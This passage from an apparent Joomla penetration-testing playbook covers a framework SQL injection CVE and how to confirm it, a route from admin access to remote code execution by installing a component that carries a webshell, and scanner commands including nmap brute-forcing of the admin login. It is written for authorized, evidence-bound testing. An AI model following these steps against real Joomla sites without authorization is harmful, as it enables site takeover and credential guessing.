4. **CVE-2025-25226 — framework database-package SQLi, carry the gating verbatim (package 1.0.0–2.1.1 and 3.0.0–3.3.1; fixed 2.2.0 / 3.4.0).** Identifier mishandling in the `quoteNameStr` method of the Joomla Framework database package — a package version gate, not a CMS version gate. The advisory's own conditions: the method is protected, has no usages in the original packages, and the stock database class is therefore **not exploitable** — only subclasses that call the vulnerable method are affected. A version match alone is not a finding; confirm the call path in the target's code or skip the claim.
5. **Phase 3 variant — extension install as the second admin→RCE route.** Beside the template editor: package a minimal component (manifest `shell.xml` + `shell.php` carrying a webshell), install through Extensions → Manage → Install, trigger at `index.php?option=com_shell`. Same evidence rules as Phase 3 — benign marker command only, artifact removed (extension uninstalled) after proof, before/after recorded.
6. **Tool-mapping additions.** droopescan supports Joomla for version enumeration and interesting-URL checks only (`droopescan scan joomla -u http://example.com`) — a passive complement to the Phase 1 manifest read, not a vulnerability oracle. CMSeeK carries a Joomla module (detection + enumeration). nmap's `http-joomla-brute` NSE exists (`userdb=`/`passdb=` wordlists, `http-joomla-brute.threads=`, `brute.firstonly=true`) — RoE-gated per §7: online `/administrator` guessing stays off production targets unless explicitly authorized in writing.
